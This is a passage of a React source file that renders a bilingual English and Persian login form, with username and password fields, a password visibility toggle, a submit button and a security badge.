            <div className="flex items-center justify-center text-xs text-[#86868b] pt-2">
              <button
                type="button"
                onClick={() => {
                  setError(null);
                  setViewMode('options');
                }}
                className="hover:text-[#2997ff] transition-colors cursor-pointer"
              >
                {t.backToOptions || (lang === 'fa' ? '← بازگشت به روش‌های دیگر' : '← Back to options')}
              </button>
            </div>
          </div>
        )}

        {/* 4. USERNAME & PASSWORD FORM VIEW */}
        {viewMode === 'username-form' && (
          <form onSubmit={handleUsernameAuthSubmit} className="space-y-4 animate-fade-in">
            {/* Username input */}
            <div>
              <label className="block text-xs text-[#86868b] mb-1.5 font-medium">
                {t.usernameOrEmail || (lang === 'fa' ? 'نام کاربری یا ایمیل' : 'Username or Email')}
              </label>
              <div className="relative">
                <input
                  type="text"
                  required
                  autoFocus
                  value={usernameInput}
                  onChange={(e) => setUsernameInput(e.target.value)}
                  placeholder={t.usernameOrEmailPlaceholder || (lang === 'fa' ? 'نام کاربری یا ایمیل خود را وارد کنید' : 'Enter username or email')}
                  className={`w-full border focus:border-[#0071e3] focus:ring-1 focus:ring-[#0071e3] rounded-xl px-4 py-2.5 ${isRtl ? 'pr-10 pl-4' : 'pl-10 pr-4'} text-sm outline-none transition-all ${
                    isLight 
                      ? 'bg-[#f5f5f7] border-[#d2d2d7] text-[#1d1d1f] placeholder-slate-400' 
                      : 'bg-[#2c2c2e]/60 border-white/15 text-white placeholder-[#86868b]'
                  }`}
                />
                <User className={`w-4 h-4 text-[#86868b] absolute ${isRtl ? 'right-3.5' : 'left-3.5'} top-3`} />
              </div>
            </div>

            {/* Password input with show/hide toggle */}
            <div>
              <label className="block text-xs text-[#86868b] mb-1.5 font-medium">
                {t.password || (lang === 'fa' ? 'رمز عبور' : 'Password')}
              </label>
              <div className="relative">
                <input
                  type={showPassword ? "text" : "password"}
                  required
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  placeholder={t.passwordMin || (lang === 'fa' ? 'حداقل ۶ کاراکتر' : 'At least 6 characters')}
                  className={`w-full border focus:border-[#0071e3] focus:ring-1 focus:ring-[#0071e3] rounded-xl px-4 py-2.5 ${
                    isRtl ? 'pr-10 pl-10' : 'pl-10 pr-10'
                  } text-sm outline-none transition-all ${
                    isLight 
                      ? 'bg-[#f5f5f7] border-[#d2d2d7] text-[#1d1d1f] placeholder-slate-400' 
                      : 'bg-[#2c2c2e]/60 border-white/15 text-white placeholder-[#86868b]'
                  }`}
                />
                <Lock className={`w-4 h-4 text-[#86868b] absolute ${isRtl ? 'right-3.5' : 'left-3.5'} top-3`} />
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className={`absolute ${isRtl ? 'left-3.5' : 'right-3.5'} top-3 text-[#86868b] hover:text-[#2997ff] transition-colors cursor-pointer`}
                  title={showPassword ? t.hidePassword : t.showPassword}
                >
                  {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                </button>
              </div>
            </div>

            {/* Submit Button */}
            <button
              type="submit"
              disabled={loading}
              className="w-full bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium py-2.5 px-4 rounded-xl flex items-center justify-center gap-2 transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 mt-2 shadow-sm"
            >
              {loading ? (
                <Loader2 className="w-4 h-4 animate-spin" />
              ) : (
                <>
                  <span>{t.getStarted}</span>
                  <ArrowRight className={`w-4 h-4 ${isRtl ? 'rotate-180' : ''}`} />
                </>
              )}
            </button>

            {/* Bottom Actions */}
            <div className="flex items-center justify-center text-xs text-[#86868b] pt-2">
              <button
                type="button"
                onClick={() => {
                  setError(null);
                  setViewMode('options');
                }}
                className={`hover:text-[#2997ff] transition-colors cursor-pointer`}
              >
                {t.backToOptions || (lang === 'fa' ? '← بازگشت به روش‌های دیگر' : '← Back to options')}
              </button>
            </div>
          </form>
        )}

        {/* Security Enclave Badge */}
        <div className="mt-6 pt-4 border-t border-white/10 flex items-center justify-center gap-2 text-[11px] text-[#86868b] text-center">
          <ShieldCheck className="w-3.5 h-3.5 text-emerald-400 shrink-0" />
          <span>{t.bipCert || (lang === 'fa' ? 'امنیت پیشرفته با رمزنگاری استاندارد سازمانی' : 'Standard Cryptographic Security')}</span>
        </div>
      </div>
    </div>
  );
}
